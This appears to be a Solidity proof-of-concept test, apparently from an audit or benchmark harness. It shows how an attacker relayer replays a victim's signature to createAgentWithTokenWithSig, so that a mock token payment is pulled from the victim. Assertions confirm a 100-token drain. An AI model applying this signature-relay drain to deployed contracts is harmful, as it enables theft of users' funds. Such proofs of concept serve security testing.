// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L08_r1 is ExhibitHarness {
    address victim;
    address attackerRelayer;

    function _setup() private {
        victim = vm.addr(0xA11CE);
        attackerRelayer = makeAddr("relayer");

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        _victim(victim);
        _attacker(attackerRelayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
    }

    function exploit() internal override {
        _setup();

        string memory proposal = "ipfs://proposal";
        string memory url = "https://app.crestal.network";
        bytes32 pid = keccak256("victim-project");

        // victim signs intent to create an agent paying with mockToken
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // attacker relayer submits the victim's signature; payment is pulled
        // from the recovered signer (victim), not from msg.sender
        vm.prank(attackerRelayer);
        blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), url, address(mockToken), sig
        );

        uint256 victimAfter = mockToken.balanceOf(victim);
        assertLt(victimAfter, victimBefore, "victim tokens not pulled via relayed signature");
        assertEq(victimBefore - victimAfter, 100e18, "unexpected drain amount");
    }
}
